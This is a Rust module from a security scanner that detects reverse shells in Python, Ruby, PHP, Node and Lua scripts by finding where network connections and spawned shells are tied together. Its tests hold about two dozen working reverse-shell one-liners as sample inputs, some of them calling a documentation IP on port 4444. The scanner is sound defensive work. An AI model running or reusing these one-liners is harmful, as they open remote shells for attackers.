//! Reverse shells in Python, Ruby, PHP, Node and Lua: a shell that the script starts in the call itself and
//! whose input or output it ties to a network connection. The names of a script are sorted into two
//! sides, those that stand for a connection and those that stand for the shell (and what is read
//! from either), and a tie is a place where the two meet: `c.pipe(sh.stdin)`, `proc_open` with the
//! socket, `$stdin.reopen(s)`, `<&3` in the shell's command line. A script that only names a shell,
//! or hands one a command, has none. What comes in and is run as a command is read by [`super::received`].

use super::decoded::Decoded;
use super::script_languages::{is_call, Commands, Language, COMMANDS_BYTES};
use super::script_tokens::{Kind, Tok};
use crate::finding::Severity;
use crate::modules::common::starts_bare_shell;
use std::collections::{BTreeSet, HashMap, HashSet};

/// What a name of the script stands for.
#[derive(Clone, Copy, PartialEq, Debug)]
pub(super) enum Side {
    Connection,
    Shell,
}

/// The modules whose functions open connections, and those functions.
fn network_modules(language: Language) -> (&'static [&'static str], &'static [&'static str]) {
    match language {
        Language::Node => (
            &["net", "tls", "node:net", "node:tls", "ws"],
            &["connect", "createconnection", "socket", "tlssocket", "createserver", "websocket"],
        ),
        Language::Python => (&["socket"], &["socket", "create_connection", "create_server"]),
        Language::Lua => (&["socket", "ssl"], &["tcp", "tcp4", "tcp6", "connect", "connect4", "connect6", "bind"]),
        _ => (&[], &[]),
    }
}

/// The calls that open a connection without a module of their own.
fn openers(language: Language) -> &'static [&'static str] {
    match language {
        Language::Ruby => &["tcpsocket", "tcpserver", "udpsocket", "sslsocket", "socket.tcp", "socket.new"],
        Language::Php => &[
            "fsockopen",
            "pfsockopen",
            "stream_socket_client",
            "stream_socket_server",
            "stream_socket_accept",
            "socket_create",
            "socket_accept",
        ],
        _ => &[],
    }
}

/// Calls that write to what they are called on, or from one of their arguments to another.
const WRITES: [&str; 14] = [
    "pipe",
    "write",
    "end",
    "send",
    "sendall",
    "puts",
    "print",
    "fwrite",
    "fputs",
    "socket_write",
    "socket_send",
    "stream_copy_to_stream",
    "copy_stream",
    "syswrite",
];
/// Calls that give what is read to a function or a block, by its parameters.
const READERS: [&str; 7] = ["on", "once", "addlistener", "each_line", "each", "each_char", "each_byte"];

/// The words this reading knows in a language, for a test that repeats each of them.
pub(super) fn known_words(language: Language) -> Vec<&'static str> {
    let (modules, _) = network_modules(language);
    let node: &[&str] = if language == Language::Node { &["net.connect", "net.createserver"] } else { &[] };
    let lua: &[&str] = if language == Language::Lua { &["socket.tcp"] } else { &[] };
    let first = |all: &'static [&'static str]| all.iter().take(2);
    let ties = ["a.pipe", "a.reopen", "a.on", "dup2", "require", "a="];
    first(openers(language)).chain(first(modules)).chain(node).chain(lua).chain(&ties).copied().collect()
}

/// How far from a word its assignment, its arguments and its function's parameters are looked for,
/// in tokens: a script of one line must not be read again from every place.
pub(super) const NEAR: usize = 24;
pub(super) const ARGUMENTS: usize = 120;

/// The name a word starts from, without the signs of a variable: `sh` of `this.sh.stdin`.
pub(super) fn root(word: &str) -> &str {
    let word = word.trim_start_matches(['@', '$']);
    let word = ["this.", "self."].iter().find_map(|own| word.strip_prefix(own)).unwrap_or(word);
    word.split('.').next().unwrap_or(word)
}

/// The last name of a word, in lower case: `pipe` of `sh.stdout.pipe`.
pub(super) fn last(word: &str) -> String {
    word.rsplit('.').next().unwrap_or(word).trim_start_matches('@').to_ascii_lowercase()
}

/// Does the word name the thing itself, or its file descriptor: `c`, `c.fileno`, not `c.write`?
fn itself(word: &str) -> bool {
    let word = word.trim_start_matches(['@', '$']);
    let word = ["this.", "self."].iter().find_map(|own| word.strip_prefix(own)).unwrap_or(word);
    word.split_once('.').is_none_or(|(_, rest)| ["fileno", "fd", "_handle", "to_i", "to_io"].contains(&rest))
}

pub(super) struct Reader<'a> {
    text: &'a str,
    pub(super) toks: Vec<Tok<'a>>,
    pub(super) language: Language,
    sides: HashMap<&'a str, Side>,
    /// Names that stand for a module of connections, and functions taken out of one.
    modules: HashSet<&'a str>,
    functions: HashSet<&'a str>,
    /// The calls that start a shell which reads its commands from its input: where, and the text.
    pub(super) shells: HashMap<usize, String>,
    /// Whether a connection is opened, and where the two sides first meet.
    pub(super) connects: bool,
    tie: Option<usize>,
    /// Python's names for modules and functions, as its imports give them.
    aliases: HashMap<&'a str, String>,
    /// Names that stand for a text, and the call that decodes the one a name stands for.
    pub(super) texts: HashMap<&'a str, &'a str>,
    pub(super) coded: HashMap<&'a str, usize>,
    /// Node's names for the modules of web requests and of programs (and the latter's functions).
    pub(super) web: HashSet<&'a str>,
    pub(super) programs: HashSet<&'a str>,
    /// Names of the answers to web requests, and of text that came in over the network.
    pub(super) answers: HashSet<&'a str>,
    pub(super) received: HashSet<&'a str>,
    /// The calls that run what came in.
    runs: BTreeSet<usize>,
}

impl<'a> Reader<'a> {
    pub(super) fn word(&self, i: usize) -> Option<&'a str> {
        self.toks.get(i)?.word().filter(|w| w.len() <= 64)
    }

    pub(super) fn is(&self, i: usize, op: u8) -> bool {
        self.toks.get(i).is_some_and(|t| t.is(op))
    }

    pub(super) fn arrow(&self, i: usize) -> bool {
        self.is(i, b'=') && self.is(i + 1, b'>')
    }

    /// Does a new statement begin at token `i`: after a `;`, or on a new line after something that
    /// does not go on?
    fn statement_begins(&self, i: usize) -> bool {
        let Some(before) = i.checked_sub(1).map(|b| &self.toks[b]) else { return true };
        let end = before.at
            + match before.kind {
                Kind::Op(b';') => return true,
                Kind::Op(op) if b"([{,=+.|&?:<>".contains(&op) => return false,
                Kind::Op(_) => 1,
                Kind::Word(w) => w.len(),
                Kind::Str(s) => s.len(),
            };
        self.text.get(end..self.toks[i].at).is_some_and(|between| between.contains('\n'))
    }

    /// The names that what stands at `i` is assigned to: `a = new b(`, `i, o = f(`, `{a, b} = f(`.
    pub(super) fn assigned(&self, i: usize) -> Vec<&'a str> {
        let mut j = i;
        for _ in 0..NEAR / 2 {
            if self.statement_begins(j) || j == 0 {
                return Vec::new();
            }
            j -= 1;
            match self.toks[j].kind {
                Kind::Op(b'=') if self.is(j + 1, b'=') || self.is(j + 1, b'>') => return Vec::new(),
                Kind::Op(b'=') => return self.names_before(j),
                Kind::Op(b'{' | b'}' | b',') => return Vec::new(),
                _ => {}
            }
        }
        Vec::new()
    }

    fn names_before(&self, equals: usize) -> Vec<&'a str> {
        let mut names = Vec::new();
        let listed = equals > 0 && (self.is(equals - 1, b'}') || self.is(equals - 1, b']'));
        for j in (equals.saturating_sub(NEAR)..equals).rev() {
            match self.toks[j].kind {
                Kind::Word(w) if names.len() < 8 => names.push(w),
                Kind::Op(b',' | b':') => continue,
                Kind::Op(b'}' | b']') if j + 1 == equals => continue,
                _ => break,
            }
            // `a b` are no two names of a list
            if !listed && !(j > 0 && self.is(j - 1, b',')) {
                break;
            }
        }
        names
    }

    /// The parameters of the first function or block that stands shortly after `i`.
    pub(super) fn parameters(&self, i: usize) -> Vec<&'a str> {
        let words = |from: usize, end: u8| {
            (from..from + 12).take_while(move |&j| j < self.toks.len() && !self.is(j, end)).filter_map(|j| self.word(j))
        };
        for j in i + 1..(i + 1 + NEAR).min(self.toks.len()) {
            if self.language == Language::Ruby {
                if self.is(j, b'|') && !self.is(j + 1, b'|') {
                    return words(j + 1, b'|').collect();
                }
            } else if self.word(j) == Some("function") {
                let open = (j + 1..j + 3).find(|&k| self.is(k, b'('));
                return open.map(|open| words(open + 1, b')').collect()).unwrap_or_default();
            } else if self.arrow(j) {
                if let Some(w) = self.word(j - 1) {
                    return vec![w];
                }
                return (j.saturating_sub(12)..j.saturating_sub(1))
                    .rev()
                    .take_while(|&k| !self.is(k, b'('))
                    .filter_map(|k| self.word(k))
                    .collect();
            }
        }
        Vec::new()
    }

    /// The tokens of the arguments of the call at `i`, at most `most`: those in its brackets, or up to
    /// the end of the statement. They end where a function begins.
    pub(super) fn arguments(&self, i: usize, most: usize) -> Vec<usize> {
        let (mut depth, mut out) = (0usize, Vec::new());
        for j in i + 1..(i + 1 + most).min(self.toks.len()) {
            let t = &self.toks[j];
            if depth == 0 && j > i + 1 && self.statement_begins(j)
                || t.word() == Some("function")
                || self.arrow(j) && self.is(j + 2, b'{')
            {
                break;
            }
            match t.kind {
                Kind::Op(b'(' | b'[' | b'{') => depth += 1,
                Kind::Op(b')' | b']' | b'}') => {
                    if depth <= 1 && self.is(i + 1, b'(') || depth == 0 {
                        break;
                    }
                    depth -= 1;
                }
                _ => out.push(j),
            }
        }
        out
    }

    /// Where argument `n` (the first is 0) of the call at `i` begins.
    pub(super) fn argument(&self, i: usize, n: usize) -> Option<usize> {
        let (mut depth, mut commas) = (0usize, 0);
        for j in (i + 2..i + 2 + ARGUMENTS).take_while(|&j| j < self.toks.len() && self.is(i + 1, b'(')) {
            if depth == 0 && commas == n {
                return Some(j);
            }
            match self.toks[j].kind {
                Kind::Op(b'(' | b'[' | b'{') => depth += 1,
                Kind::Op(b')' | b']' | b'}') => depth = depth.checked_sub(1)?,
                Kind::Op(b',') if depth == 0 => commas += 1,
                _ => {}
            }
        }
        None
    }

    pub(super) fn give(&mut self, names: Vec<&'a str>, side: Side) {
        for name in names {
            self.sides.insert(root(name), side);
        }
    }

    /// The side of what stands at `j`: a name's, a call's that opens a connection or starts a shell,
    /// or that of PHP's `"$input"`.
    pub(super) fn side(&self, j: usize) -> Option<Side> {
        if self.shells.contains_key(&j) || self.runs.contains(&j) {
            return Some(Side::Shell);
        }
        match self.toks.get(j)?.kind {
            Kind::Word(w) if w.len() <= 64 => {
                if self.opens(j) {
                    return Some(Side::Connection);
                }
                self.sides.get(root(w)).copied().filter(|_| !w.starts_with('.'))
            }
            Kind::Str(s) if s.len() <= 64 && s.starts_with('$') => self.sides.get(root(s.trim_end())).copied(),
            _ => None,
        }
    }

    /// Does the word at `i` open a connection?
    fn opens(&self, i: usize) -> bool {
        let Some(word) = self.word(i) else { return false };
        let (modules, members) = network_modules(self.language);
        if self.language == Language::Python {
            let full = self.full_name(i).unwrap_or_else(|| word.to_string());
            return full
                .split_once('.')
                .is_some_and(|(module, name)| modules.contains(&module) && members.contains(&name))
                && self.is(i + 1, b'(');
        }
        if !modules.is_empty() {
            let member = || members.contains(&last(word).as_str());
            if word.starts_with('.') {
                // `require('net').connect(`
                return member() && self.required(i, modules);
            }
            if !word.contains('.') {
                return self.functions.contains(word)
                    && (self.is(i + 1, b'(') || self.word(i.max(1) - 1) == Some("new"));
            }
            return (self.modules.contains(root(word)) || modules.contains(&root(word))) && member();
        }
        let lower = word.trim_start_matches('@').to_ascii_lowercase();
        openers(self.language).iter().any(|o| lower.strip_prefix(o).is_some_and(|r| r.is_empty() || r.starts_with('.')))
    }

    /// Does `require('net')` of one of these modules stand right before token `i`?
    pub(super) fn required(&self, i: usize, modules: &[&str]) -> bool {
        let end = i - usize::from(i > 0 && self.is(i - 1, b')'));
        end > 0 && matches!(self.toks[end - 1].kind, Kind::Str(s) if modules.contains(&s))
    }

    /// What Python calls the word at `i`, when an import gave it another name.
    pub(super) fn full_name(&self, i: usize) -> Option<String> {
        full_name(&self.toks, &self.aliases, i)
    }

    /// Names given to a module of connections: `n = require('net')`, `{connect} = require('net')`,
    /// `import n from 'net'`.
    fn name_modules(&mut self, i: usize) {
        if let Some((names, taken_out)) = self.names_of_module(i, network_modules(self.language).0) {
            if taken_out { &mut self.functions } else { &mut self.modules }.extend(names);
        }
    }

    /// The names that the script gives to the module the string at `i` names, when it is one of
    /// `modules`, and whether they are functions taken out of it.
    pub(super) fn names_of_module(&self, i: usize, modules: &[&str]) -> Option<(Vec<&'a str>, bool)> {
        let Kind::Str(s) = self.toks[i].kind else { return None };
        if !modules.contains(&s) || i == 0 {
            return None;
        }
        let asked = i - 1 - usize::from(i > 1 && self.is(i - 1, b'('));
        let (names, taken_out) = match self.word(asked) {
            Some("require") => {
                let names = self.assigned(asked);
                let equals = (asked.saturating_sub(NEAR)..asked).rev().find(|&j| self.is(j, b'='));
                (names, equals.is_some_and(|e| e > 0 && self.is(e - 1, b'}')))
            }
            Some("from") if asked > 0 => {
                let out = self.is(asked - 1, b'}');
                let from = asked - usize::from(out);
                let words = (from.saturating_sub(NEAR)..from).rev().take_while(|&j| !self.is(j, b'{'));
                let names = words.filter_map(|j| self.word(j)).take_while(|w| *w != "import");
                (names.take(if out { 8 } else { 1 }).collect(), out)
            }
            _ => return None,
        };
        Some((names, taken_out))
    }

    /// Sort the names that the word at `i` gives a side to.
    fn sort_names(&mut self, i: usize) {
        self.name_modules(i);
        self.name_node_modules(i);
        let Some(word) = self.word(i) else { return };
        if self.opens(i) {
            self.connects = true;
            self.give(self.assigned(i), Side::Connection);
            if self.language == Language::Python {
                self.give(self.given_as(i), Side::Connection);
            } else if self.language == Language::Ruby || last(word) == "createserver" {
                self.give(self.parameters(i), Side::Connection);
            }
        } else if self.shells.contains_key(&i) {
            self.give(self.assigned(i), Side::Shell);
            self.give(self.parameters(i), Side::Shell);
            // `proc_open($shell, $how, $pipes)`
            if last(word) == "proc_open" {
                let pipes = self.argument(i, 2).and_then(|third| self.word(third));
                self.give(pipes.into_iter().collect(), Side::Shell);
            }
        } else if self.language == Language::Python && word.ends_with(".accept") {
            if self.side(i) == Some(Side::Connection) {
                self.give(self.assigned(i), Side::Connection);
            }
        } else if self.is(i + 1, b'=') && !self.is(i + 2, b'=') && !self.arrow(i + 1) {
            // Python's `f(a=b)` gives no name of the script a value
            if self.language == Language::Python && !self.statement_begins(i) && !self.is(i.max(1) - 1, b',') {
                return;
            }
            let value = self.arguments(i + 1, NEAR);
            if let Some(side) = value.into_iter().find_map(|j| self.side(j)) {
                self.give(vec![word], side);
            }
        } else if READERS.contains(&last(word).as_str()) {
            let connection = matches!(self.toks.get(i + 2).map(|t| t.kind), Some(Kind::Str("connection")));
            let side = if connection && self.connects { Some(Side::Connection) } else { self.before(i) };
            if let Some(side) = side {
                self.give(self.parameters(i), side);
            }
        }
    }

    /// The side of what the call at `i` is made on: `c` of `c.write(`, of `c:send(`, or what stands
    /// before the dot of `spawn('/bin/sh').stdout.pipe(`.
    pub(super) fn before(&self, i: usize) -> Option<Side> {
        let word = self.word(i)?;
        if word.starts_with('.') {
            let mut j = i;
            for _ in 0..NEAR {
                if j == 0 || self.statement_begins(j) && !self.toks[j].word().is_some_and(|w| w.starts_with('.')) {
                    return None;
                }
                j -= 1;
                if let Some(side) = self.side(j) {
                    return Some(side);
                }
            }
            return None;
        }
        if word.contains('.') {
            return self.side(i);
        }
        (i > 1 && self.is(i - 1, b':')).then(|| self.side(i - 2)).flatten()
    }

    /// The name Python's `with f() as name:` gives what the call at `i` gives.
    fn given_as(&self, i: usize) -> Vec<&'a str> {
        let mut after = (i + 1..i + 1 + NEAR).take_while(|&j| j < self.toks.len() && !self.statement_begins(j));
        after.find(|&j| self.word(j) == Some("as")).and_then(|j| self.word(j + 1)).into_iter().collect()
    }

    /// May the argument at `j` be what the program reads and writes? In Python those are named.
    fn is_its_input(&self, j: usize) -> bool {
        self.language != Language::Python
            || j > 1 && self.is(j - 1, b'=') && matches!(self.word(j - 2), Some("stdin" | "stdout" | "stderr"))
    }

    /// Do a connection and the shell meet at the word at `i`?
    fn meets(&self, i: usize) -> bool {
        let Some(word) = self.word(i) else { return false };
        if let Some(text) = self.shells.get(&i) {
            return hands_descriptor(text)
                || self.arguments(i, ARGUMENTS).into_iter().filter(|&j| self.is_its_input(j)).any(|j| {
                    self.side(j) == Some(Side::Connection) && self.word(j).is_none_or(|w| itself(w) || self.opens(j))
                });
        }
        let name = last(word);
        if name == "dup2" {
            return true;
        }
        if name == "reopen" {
            return self.arguments(i, 8).into_iter().any(|j| self.side(j) == Some(Side::Connection));
        }
        if !WRITES.contains(&name.as_str()) {
            return false;
        }
        let mut sides: Vec<Side> = self.before(i).into_iter().collect();
        sides.extend(self.arguments(i, NEAR).into_iter().filter_map(|j| self.side(j)));
        sides.contains(&Side::Connection) && sides.contains(&Side::Shell)
    }
}

/// Does the shell's command line take its input or output from an open file: `<&3`, `>&%d`?
fn hands_descriptor(text: &str) -> bool {
    text.match_indices(['<', '>']).any(|(at, _)| {
        let Some(after) = text[at + 1..].strip_prefix('&') else { return false };
        after.starts_with(['%', '$', '#'])
            || after.starts_with(|c: char| c.is_ascii_digit() && c > '2')
            || after.starts_with(['1', '2']) && after[1..].starts_with(|c: char| c.is_ascii_digit())
    })
}

/// What Python calls the word at `i`: by its imports' names, or `__import__("os").system`.
pub(super) fn full_name(toks: &[Tok], aliases: &HashMap<&str, String>, i: usize) -> Option<String> {
    let word = toks[i].word().filter(|w| w.len() <= 64)?;
    if word.starts_with('.') {
        let asks = |j: usize| matches!(toks[j].word(), Some("__import__" | "importlib.import_module"));
        let module = match (i >= 4 && toks[i - 1].is(b')') && asks(i - 4)).then(|| toks[i - 2].kind)? {
            Kind::Str(module) if module.len() <= 64 => module,
            _ => return None,
        };
        return Some(format!("{module}{word}"));
    }
    let (head, rest) = word.split_at(word.find('.').unwrap_or(word.len()));
    aliases.get(head).map(|full| format!("{full}{rest}"))
}

/// The calls of the script that start a shell which reads its commands from its input.
fn shells(reader: &mut Commands) -> HashMap<usize, String> {
    let mut found = HashMap::new();
    reader.each(
        |command| {
            if starts_bare_shell(&command.text) {
                found.insert(command.token, command.text);
            }
        },
        |_| {},
    );
    // a name that one of several texts is given to, or a choice in the call itself:
    // `spawn(windows ? 'cmd.exe' : '/bin/sh')`
    let (toks, mut names) = (&reader.toks, HashSet::new());
    let shell = |j: usize| matches!(toks[j].kind, Kind::Str(s) if s.len() <= 64 && starts_bare_shell(s));
    // a `=` that is no part of `==`
    let equals = |j: usize| toks.get(j).is_some_and(|t| t.is(b'='));
    let sets = |j: usize| equals(j) && !equals(j + 1) && !equals(j - 1);
    for i in 0..toks.len() {
        if i % 1024 == 0 && crate::deadline::passed() {
            break;
        }
        let Some(word) = toks[i].word() else { continue };
        let near = |from: usize| from..(from + NEAR / 2).min(toks.len());
        if toks.get(i + 1).is_some_and(|t| t.is(b'=')) {
            let mut value = near(i + 2).take_while(|&j| !toks[j].is(b';') && !toks[j].is(b'(') && !sets(j));
            if value.any(shell) {
                names.insert(word);
            }
            continue;
        }
        let call = toks.get(i + 1).is_some_and(|t| t.is(b'(')) && !found.contains_key(&i);
        if !call || !is_call(toks, i, super::script_languages::command_calls(reader.language), reader.language) {
            continue;
        }
        let first: Vec<usize> = near(i + 2).take_while(|&j| !toks[j].is(b',') && !toks[j].is(b')')).collect();
        let after = first.last().map_or(i + 2, |j| j + 1);
        let commanded = near(after).any(|j| matches!(toks[j].kind, Kind::Str(s) if s == "-c" || s == "/c"));
        if !commanded && first.iter().any(|&j| shell(j) || toks[j].word().is_some_and(|w| names.contains(w))) {
            found.insert(i, String::new());
        }
    }
    found
}

/// What one script does with the network and with coded text.
#[derive(Default)]
pub(super) struct Read {
    /// A shell or commands over the network: how serious, why, and where.
    pub shell: Option<(Severity, String, usize)>,
    /// Coded text it runs.
    pub decoded: Vec<Decoded>,
    /// Why not all of it was judged.
    pub cut: Option<&'static str>,
}

/// Read a script for a reverse shell and for coded text that it runs, at most `left` bytes of that.
/// `inside`: the text is code given to `eval`.
pub(super) fn read(text: &str, language: Language, inside: bool, left: usize) -> Read {
    if matches!(language, Language::Shell | Language::Perl) {
        return Read::default();
    }
    let mut commands = Commands::new(text, language, inside, COMMANDS_BYTES);
    let shells = shells(&mut commands);
    let first = shells.keys().min().copied();
    let mut r = Reader {
        text,
        toks: commands.toks,
        language,
        sides: HashMap::new(),
        modules: HashSet::new(),
        functions: HashSet::new(),
        shells,
        connects: false,
        tie: None,
        aliases: commands.aliases,
        texts: commands.texts,
        web: HashSet::new(),
        programs: HashSet::new(),
        answers: HashSet::new(),
        received: HashSet::new(),
        coded: HashMap::new(),
        runs: BTreeSet::new(),
    };
    let (mut decoded, mut left, mut cut) = (Vec::new(), left, None);
    // twice: a function may use names that are given further down
    for round in 0..2 {
        for i in 0..r.toks.len() {
            if i % 1024 == 0 && crate::deadline::passed() {
                break;
            }
            r.sort_names(i);
            r.follow(i);
            r.name_coded(i);
            if r.runs_text(i) {
                if !r.shells.contains_key(&i) && r.runs_received(i) {
                    r.runs.insert(i);
                    r.answers_of(i);
                }
                if round == 1 && left > 0 {
                    decoded.extend(r.decoded_at(i, &mut left, &mut cut));
                }
            }
            if round == 1 && r.tie.is_none() && (r.connects && r.meets(i) || r.carries_answer(i)) {
                r.tie = Some(i);
            }
        }
    }
    Read { shell: r.verdict(first).map(|(severity, why, i)| (severity, why.to_string(), r.toks[i].at)), decoded, cut }
}

impl Reader<'_> {
    /// Critical when a shell is started and its input or output tied to a connection, or commands
    /// from one are run and answered; High when they are run only; Medium when the script starts a
    /// shell (at `first`) and opens a connection and nothing shows that they belong together.
    fn verdict(&self, first: Option<usize>) -> Option<(Severity, &'static str, usize)> {
        if let Some(&run) = self.runs.first() {
            return Some(match self.tie {
                Some(_) => (
                    Severity::Critical,
                    "a reverse shell: runs the commands it gets over the network and sends the answers",
                    run,
                ),
                None => (Severity::High, "runs what it gets over the network as a command or code", run),
            });
        }
        let first = first.filter(|_| self.connects)?;
        match self.tie {
            Some(tie) => Some((
                Severity::Critical,
                "a reverse shell: the script connects over the network and hands the connection a shell",
                tie,
            )),
            // most programs in Python that start a shell and open a connection do so for two reasons
            None if self.language == Language::Python => None,
            None => {
                Some((Severity::Medium, "starts a shell that reads commands, and connects over the network", first))
            }
        }
    }
}

#[cfg(test)]
mod tests {
    use super::*;
    use Language::{Lua, Node, Php, Ruby};

    fn level(text: &str, language: Language) -> Option<Severity> {
        read(text, language, true, COMMANDS_BYTES).shell.map(|(severity, _, _)| severity)
    }

    #[test]
    fn a_shell_tied_to_a_connection_is_critical() {
        for (language, text) in [
            (Ruby, "s=TCPSocket.new('203.0.113.9',4444);exec sprintf(\"/bin/sh -i <&%d >&%d 2>&%d\",s,s,s)"),
            (Ruby, "s=TCPSocket.open('h',1).to_i\nexec \"/bin/sh -i <&#{s} >&#{s}\""),
            (Ruby, "c = TCPSocket.new('h', 1)\n$stdin.reopen(c)\n$stdout.reopen c\nexec '/bin/sh -i'"),
            (Ruby, "s = Socket.tcp('h', 1)\nspawn '/bin/bash', [:in, :out, :err] => s"),
            (Ruby, "s = TCPSocket.new 'h', 1\nOpen3.popen3('/bin/sh') do |i, o, e|\n while l = s.gets\n i.puts l\n end\nend"),
            (Ruby, "TCPSocket.open('h', 1) { |s| IO.popen('/bin/sh', 'r+') { |sh| IO.copy_stream(s, sh) } }"),
            (Php, "$s=fsockopen('h',1);$p=proc_open('/bin/sh -i',array(0=>$s,1=>$s,2=>$s),$pipes);"),
            (Php, "$s=fsockopen('h',1);exec('/bin/sh -i <&3 >&3 2>&3');"),
            (Php, "$how=[['pipe','r'],['pipe','w']];$sh='uname -a; id; /bin/sh -i';$sock = @fsockopen($ip,$p);\n$pr=proc_open($sh,$how,$pipes);while(1){$in=fread($sock,1400);fwrite($pipes[0],$in);}"),
            (Php, "$s=stream_socket_client('tcp://h:1');$d=[$s,$s,$s];proc_open('sh',$d,$x);"),
            (Node, "const net=require('net'),cp=require('child_process');const sh=cp.spawn('/bin/sh',[]);const c=new net.Socket();c.connect(1,'h',()=>{c.pipe(sh.stdin);sh.stdout.pipe(c)})"),
            (Node, "const {connect}=require('net');const c=connect(1,'h');require('child_process').spawn('sh',{stdio:[c,c,c]})"),
            (Node, "import * as n from 'node:net'\nimport {spawn} from 'child_process'\nconst c = n.connect(1, 'h')\nspawn('/bin/bash', ['-i']).stdout.pipe(c)"),
            (Node, "var c=require('net').connect(1,'h');var s=process.platform=='win32'?'cmd.exe':'/bin/sh';var p=require('child_process').spawn(s);c.on('data',function(d){p.stdin.write(d)})"),
            (Node, "require('net').createServer(c => { const p = exec('/bin/sh'); p.stdout.on('data', d => c.write(d)) }).listen(1)"),
            (Lua, "local s=require('socket');local t=s.tcp();t:connect('h',1);os.execute('/bin/sh -i <&3 >&3 2>&3')"),
            (Lua, "local c = require('socket').connect('h', 1)\nlocal f = io.popen('/bin/sh -i', 'r')\nlocal b = f:read('*a')\nc:send(b)"),
        ] {
            assert_eq!(level(text, language), Some(Severity::Critical), "{text}");
        }
    }

    #[test]
    fn a_shell_and_a_connection_without_a_tie_are_medium() {
        for (language, text) in [
            (Ruby, "db = TCPSocket.new('h', 1)\ndb.puts 'x'\nsystem('/bin/bash')"),
            (Php, "$r=fsockopen('h',1);fwrite($r,'PING');passthru('/bin/sh');"),
            (Node, "const net=require('net');const c=net.connect(1,'h');c.write('x');spawn('bash',{stdio:'inherit'})"),
            (Lua, "local c = require('socket').connect('h', 1)\nos.execute('sh')"),
        ] {
            assert_eq!(level(text, language), Some(Severity::Medium), "{text}");
        }
    }

    #[test]
    fn a_script_that_names_a_shell_or_hands_it_a_command_is_no_reverse_shell() {
        for (language, text) in [
            (Node, "const {exec}=require('child_process');exec('ls',{shell:'/bin/sh'})"),
            (Node, "const net=require('net');net.connect(1,'h');spawn(process.env.SHELL||'/bin/sh',['-c','git pull'])"),
            (Node, "const net=require('net');const c=net.connect(1,'h');const p=spawn('sh',['-c','make']);p.stdout.pipe(c)"),
            (Node, "const net=require('net');net.connect(1);if(shell==='/bin/sh')exec('ls')"),
            (Php, "$r=new Redis();$r->connect('127.0.0.1');if(file_exists('/bin/sh')){exec('ls');}"),
            (Php, "$s=fsockopen('h',1);exec('/bin/sh /opt/x.sh');"),
            (Ruby, "s = TCPSocket.new('h', 1)\nsystem('/bin/sh', '-c', 'ls')"),
            (Ruby, "s = TCPSocket.new('h', 1)\nputs '/bin/sh'"),
        ] {
            assert_eq!(level(text, language), None, "{text}");
        }
    }
}
